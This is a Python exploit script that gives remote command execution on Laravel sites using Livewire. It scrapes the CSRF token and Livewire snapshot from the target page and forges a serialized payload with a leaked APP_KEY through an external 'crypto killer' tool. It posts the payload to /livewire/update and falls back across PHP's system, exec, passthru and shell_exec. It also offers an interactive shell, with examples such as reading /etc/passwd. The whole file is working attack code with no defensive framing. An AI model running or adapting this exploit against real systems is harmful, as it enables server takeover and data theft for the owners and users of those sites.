#!/usr/bin/env python3
"""
Laravel RCE via Livewire + Crypto Killer
Usage:
  python3 rce.py <command>          - Execute single command
  python3 rce.py                    - Interactive shell mode
Examples:
  python3 rce.py id
  python3 rce.py "cat /etc/passwd"
  python3 rce.py ls
"""
import requests
import re
import json
import sys
import os
import subprocess

requests.packages.urllib3.disable_warnings()

APP_KEY = "base64:"
TARGET = "https://.com"
UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"

# Auto-detect paths
SCRIPT_DIR = os.path.dirname(os.path.abspath(__file__))
if os.path.exists(os.path.join(SCRIPT_DIR, "laravel_crypto_killer.py")):
    KILLER_SCRIPT = os.path.join(SCRIPT_DIR, "laravel_crypto_killer.py")
    EXPLOITS_DIR = os.path.join(SCRIPT_DIR, "exploits")
else:
    KILLER_SCRIPT = os.path.join(SCRIPT_DIR, "laravel-crypto-killer", "laravel_crypto_killer.py")
    EXPLOITS_DIR = os.path.join(SCRIPT_DIR, "laravel-crypto-killer", "exploits")

REQUEST_JSON = os.path.join(EXPLOITS_DIR, "request_cmd.json")


def get_csrf_and_snapshot(session):
    """Get CSRF token and Livewire snapshot from target"""
    r = session.get(TARGET, verify=False, headers={"User-Agent": UA})

    csrf_m = re.search(r'data-csrf="([^"]+)"', r.text)
    if not csrf_m:
        csrf_m = re.search(r'csrf-token"\s+content="([^"]+)"', r.text)
    if not csrf_m:
        csrf_m = re.search(r'"csrfToken":\s*"([^"]+)"', r.text)
    if not csrf_m:
        print("[-] Could not find CSRF token")
        return None, None

    csrf_token = csrf_m.group(1)

    snapshots = re.findall(r'wire:snapshot="([^"]*)"', r.text)
    if not snapshots:
        print("[-] No Livewire snapshots found")
        return csrf_token, None

    snap_decoded = snapshots[0].replace("&quot;", '"').replace("&amp;", "&").replace("&#039;", "'")

    return csrf_token, snap_decoded


def build_request_json(csrf_token, snapshot):
    """Build the Livewire request JSON file"""
    real_request = {
        "_token": csrf_token,
        "components": [{
            "snapshot": snapshot,
            "updates": {},
            "calls": [{"path": "", "method": "__call", "params": []}]
        }]
    }

    os.makedirs(EXPLOITS_DIR, exist_ok=True)
    with open(REQUEST_JSON, "w") as f:
        json.dump(real_request, f)


def execute(session, csrf_token, cmd, func="system"):
    """Execute a command on the target"""
    # Generate exploit payload via crypto killer
    result = subprocess.run(
        [sys.executable, KILLER_SCRIPT, "exploit", "-e", "livewire",
         "-k", APP_KEY, "-j", REQUEST_JSON, "-f", func, "-p", cmd],
        capture_output=True, text=True, cwd=SCRIPT_DIR
    )

    if result.returncode != 0 and not result.stdout.strip():
        print(f"[-] Crypto killer error: {result.stderr}")
        return None

    payload = result.stdout.strip()
    if not payload:
        print(f"[-] Empty payload from crypto killer")
        return None

    # Send exploit
    r = session.post(
        f"{TARGET}/livewire/update",
        data=payload,
        headers={
            "Content-Type": "application/json",
            "X-CSRF-TOKEN": csrf_token,
            "X-Livewire": "true",
            "Accept": "application/json",
            "User-Agent": UA,
            "Referer": TARGET,
            "X-Requested-With": "XMLHttpRequest",
        },
        verify=False,
        timeout=30,
    )

    # Extract command output (appears before JSON response)
    body = r.text
    if "{" in body:
        cmd_output = body[:body.index("{")].strip()
    else:
        cmd_output = body.strip()

    return cmd_output, body


def single_command(cmd):
    """Execute a single command and exit"""
    s = requests.Session()

    print(f"[*] Executing: {cmd}")
    csrf_token, snapshot = get_csrf_and_snapshot(s)
    if not csrf_token or not snapshot:
        print("[-] Failed to get CSRF/snapshot")
        return

    build_request_json(csrf_token, snapshot)

    # Try system() first, fallback to exec/passthru
    for func in ["system", "exec", "passthru", "shell_exec"]:
        print(f"[*] Executing: {func}('{cmd}')")
        output, raw = execute(s, csrf_token, cmd, func)
        if output:
            print(f"\n[+] Command output:\n{output}")
            return
        
    print(f"[-] No output from any function. Command may still have executed.")


def interactive_shell():
    """Interactive shell mode"""
    print("""
================================================================
     Laravel RCE Shell - Livewire Exploit
     Target: https://target.com
================================================================
""")

    s = requests.Session()
    print("[*] Getting CSRF token and snapshot...")
    csrf_token, snapshot = get_csrf_and_snapshot(s)
    if not csrf_token or not snapshot:
        print("[-] Failed to initialize. Exiting.")
        return

    build_request_json(csrf_token, snapshot)
    print("[+] Ready! Type commands or 'exit' to quit.\n")

    while True:
        try:
            cmd = input("shell$ ").strip()
            if not cmd:
                continue
            if cmd.lower() in ["exit", "quit"]:
                break
            if cmd.lower() == "refresh":
                csrf_token, snapshot = get_csrf_and_snapshot(s)
                build_request_json(csrf_token, snapshot)
                print("[+] Session refreshed")
                continue

            # Debug mode: prefix with "raw " to see full response
            debug = False
            actual_cmd = cmd
            if cmd.startswith("raw "):
                debug = True
                actual_cmd = cmd[4:]

            # Replace spaces with ${IFS} to bypass serialization issues
            # Commands with spaces/args break in the crypto killer payload
            shell_cmd = actual_cmd.replace(" ", "${IFS}")

            output, raw_resp = execute(s, csrf_token, shell_cmd, "system")

            if debug:
                print(f"[RAW RESPONSE ({len(raw_resp)} bytes)]:")
                print(raw_resp[:2000])
                print("---")

            if output:
                print(output)
            else:
                print("[no output]")

        except KeyboardInterrupt:
            print("\n[*] Use 'exit' to quit")
        except EOFError:
            break


if __name__ == "__main__":
    if len(sys.argv) > 1:
        # Single command mode: python3 rce.py id
        cmd = " ".join(sys.argv[1:])
        single_command(cmd)
    else:
        # Interactive mode: python3 rce.py
        interactive_shell()
